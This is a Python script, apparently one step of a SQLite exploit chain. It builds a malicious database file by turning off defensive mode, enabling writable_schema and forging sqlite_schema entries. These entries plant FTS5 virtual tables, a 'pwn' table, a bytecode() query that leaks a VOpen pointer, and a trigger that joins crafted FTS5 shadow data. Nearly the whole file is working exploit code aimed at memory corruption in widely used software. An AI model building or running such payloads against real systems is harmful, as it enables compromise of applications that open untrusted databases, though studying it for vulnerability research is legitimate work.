#!/usr/bin/env python3
"""Step 3: static reproduction in the trigger context (both FTS5 vtabs in vacuum_db).
main: p_tx_* (tx shadow rows) + p_* (ty shadow rows) + go + views;
forged rows: pass1 lp/pwn ; pass2 vtab tx, vtab v (vacuum_db) + trigger that fills
tx/v from p_tx_*/p_* and runs the join query `tx('a*') AS x CROSS JOIN v('a*') AS y`.
Usage: gen_step3.py <src_join.db> <out.db>"""
import os, subprocess, sys

SQLITE = "/tmp/dyn-payload/sqlite3_354"
SRC = sys.argv[1] if len(sys.argv) > 1 else "/tmp/dyn-payload/xz_2048_fake.db"
DB = sys.argv[2] if len(sys.argv) > 2 else "/tmp/dyn-payload/s3.db"


def run(db, sql):
    p = subprocess.run([SQLITE, db], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s\n%s" % (p.returncode, p.stderr, p.stdout))
    return p


if os.path.exists(DB):
    os.remove(DB)
sql = """.dbconfig defensive off
ATTACH '%s' AS s;
CREATE TABLE p_tx_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_tx_data SELECT * FROM s.tx_data;
CREATE TABLE p_tx_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_tx_idx SELECT * FROM s.tx_idx;
CREATE TABLE p_tx_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_tx_docsize SELECT * FROM s.tx_docsize;
CREATE TABLE p_tx_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_tx_config SELECT * FROM s.tx_config;
CREATE TABLE p_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_data SELECT * FROM s.ty_data;
CREATE TABLE p_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_idx SELECT * FROM s.ty_idx;
CREATE TABLE p_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_docsize SELECT * FROM s.ty_docsize;
CREATE TABLE p_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_config SELECT * FROM s.ty_config;
DETACH s;
CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft(a) VALUES('hello world');
CREATE TABLE go(x);
INSERT INTO go VALUES(1);
CREATE VIEW lp AS SELECT 'decoy_lp' AS v;
CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z;
CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0;
CREATE VIEW v_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW v_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW v_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW v_config AS SELECT 1 AS k, 2 AS v WHERE 0;
""" % SRC
run(DB, sql)

trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
        "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM p_tx_data; "
        "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
        "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
        "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
        "DELETE FROM v_data; INSERT INTO v_data SELECT * FROM p_data; "
        "DELETE FROM v_idx; INSERT INTO v_idx SELECT * FROM p_idx; "
        "DELETE FROM v_docsize; INSERT INTO v_docsize SELECT * FROM p_docsize; "
        "DELETE FROM v_config; INSERT INTO v_config SELECT * FROM p_config; "
        "INSERT INTO pwn SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y; "
        "END")
esc = lambda s: s.replace("'", "''")
ios = "CREATE VIRTUAL TABLE %s USING fts5(c0, content='')"
trap = [".dbconfig defensive off", "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',2,"
        "'CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode(''SELECT rowid FROM ft'') WHERE opcode=''VOpen''');",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,"
        "'CREATE TABLE IF NOT EXISTS pwn(z)');",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','txcreate','tx',0,'%s');" % esc(ios % 'tx'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'%s');" % esc(ios % 'v'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','go',0,'%s');" % esc(trig),
        "PRAGMA writable_schema=RESET;"]
run(DB, "\n".join(trap) + "\n")
print("built", DB)
